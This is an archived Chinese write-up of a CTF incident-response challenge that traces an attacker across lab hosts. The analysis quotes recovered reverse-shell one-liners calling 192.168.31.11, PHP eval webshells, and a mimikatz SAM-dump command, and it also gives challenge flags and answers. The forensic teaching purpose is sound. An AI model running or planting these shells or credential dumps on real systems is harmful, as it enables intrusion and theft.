---
title: Parloo杯应急响应-畸形的爱
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2025/05/21/Parloo%E6%9D%AF%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E7%95%B8%E5%BD%A2%E7%9A%84%E7%88%B1
published_at: '2025-05-21'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 简介12by：第二届"Parloo 杯"CTF 应急响应挑战赛-畸形的爱压缩包密码：Parloo&zgsfsys&onefox&solar**juyt 网络拓扑 资产清单 主机名 操作系统登录 服务登录 WebServer root/root
  webserver/webserver SQL服务器 sql/sq
license: 版权归原作者所有
content_hash: sha256:db0d964429ebb02c1b5d82ac5d38ae3387be4d9c3ceba561334bea8d82159e05
---

> **原文标题**：Parloo杯应急响应-畸形的爱
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2025/05/21/Parloo%E6%9D%AF%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-%E7%95%B8%E5%BD%A2%E7%9A%84%E7%88%B1>
> **发布日期**：2025-05-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
by：第二届"Parloo 杯"CTF 应急响应挑战赛-畸形的爱
压缩包密码：Parloo&zgsfsys&onefox&solar**juyt
```

## 网络拓扑

![image-20250521155914167](./images/01.webp)

## 资产清单

| 主机名 | 操作系统登录 | 服务登录 |
| --- | --- | --- |
| WebServer | root/root | webserver/webserver |
| SQL服务器 | sql/sql |  |
| Windows7 PC1 | administrator/wmx666 |  |
| Windows10 PC2 | administrator/zjl@123 |  |

## 应急响应题目

### 1.攻击者ip地址1：

![image-20250521165704041](./images/02.webp)

 登录root用户，查看历史命令，启动了nginx服务，查看nginx日志 过滤发现192.168.31.240大量访问a.php，定位到a.php为一句话木马

![image-20250521170006504](./images/03.webp)

```
故攻击者IP为192.168.31.240
```

### 2.攻击者ip地址2：

历史命令发现存在docker服务

![image-20250521171429472](./images/04.webp)

> 靶机给到我们是挂起状态，我们启动时由于架构问题需要重新启动，故手动启动容器

```
跟进容器网页目录存在clean.sh程序，查看发现反弹shell
192.168.31.11
```

### 3.暴力破解开始时间：

`docker logs 6801404902b1|grep 192.168.31.240` 查看8080服务日志

![image-20250521181505685](./images/05.webp)

```
2025:03:05:58
```

### 4.flag1：

![image-20250521173341481](./images/06.webp)

 在PC2中存在everythins直接全局搜 在Tasks中搜到flag1

```
palu{pc3_zgsfqwerlkssaw}
```

### 5.flag2:

![image-20250521173737215](./images/07.webp)

```
在flag1中存在C:\Program Files (x86)\Microsoft\a.bat
跟进得到
palu{nizhidaowoyouduoainima}
```

### 6.flag3:

![image-20250521172939771](./images/08.webp)

 在/var/www/html首页中获得到数据库账号密码 8080服务刚好为phpmyadmin跟进库看是否存在 在id14中发现flag3

![image-20250521173151447](./images/09.webp)

```
palu{sqlaabbccsbwindows}
```

### 钓鱼文件的哈希32位大写

![image-20250521173920217](./images/10.webp)

![image-20250521174230068](./images/11.webp)

![image-20250521174456249](./images/12.webp)

2977CDAB8F3EE5EFDDAE61AD9F6CF203

### 7.webshell密码1：

![image-20250521172128969](./images/13.webp)

```
在8061服务日志下过滤POST定位到/uploads/shell.php
跟进得到内容
<?php eval($_POST['hack']); ?>
故为hack
```

### 8.webshell密码2：

由1可得

```
/var/www/html/a.php
<?php eval($_POST[00232]); ?>
故为00232
```

### 9.攻击者开放端口(1,2,3)

由题二已知8061端口存在clean.sh

![image-20250521182837811](./images/14.webp)

```sh
echo 'OK';
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.31.11 1133 >/tmp/f
nc -c sh 192.168.31.11 1133
sh -i >& /dev/tcp/192.168.31.11/1133
```

![image-20250521183052299](./images/15.webp)

> 有可能是重启了靶机的原因还是 不存在/tmp/.sh 直接取证镜像

![image-20250521183833864](./images/16.png)

```sh
/bin/bash -i >& /dev/tcp/192.168.31.11/1144 0>&1
```

查看PC1端口连接情况

![image-20250521180729615](./images/17.png)

```
1133,1144,8084
```

### 10.隐藏账户的密码：

PC2中存在隐藏用户

![image-20250521181836088](./images/18.webp)

 导出C:\Windows\System32\config文件夹下的SAM、SYSTEM mimikatz获取ntlm

`lsadump::sam /sam:SAM /system:SYSTEM`

![image-20250521182310320](./images/19.webp)

![99231b8e9de1d06fb66901d08958caa](./images/20.webp)

```
wmx_love
```

### 11.[溯源]攻击者的邮箱：

逆向简历.exe

![image-20250521175350560](./images/21.webp)

```
得到C:\Users\n0k4u\source\repos\Project2\x64\Release\Project2.pdb
直接搜n0k4u用户名搜到github ID
```

![image-20250521175524079](./images/22.webp)

![image-20250521180121144](./images/23.png)

> [https://api.github.com/users/用户名/events/public](https://api.github.com/users/%E7%94%A8%E6%88%B7%E5%90%8D/events/public)

```
通过https://api.github.com/users/n0k4u/events/public接口
查到邮箱
n0k4u@outlook.com
```

### 12.[溯源]flag4：

根据11给的密语搜QQ号得到flag4

![image-20250521175701703](./images/24.webp)

```
palu{loveyouibiejv}
```
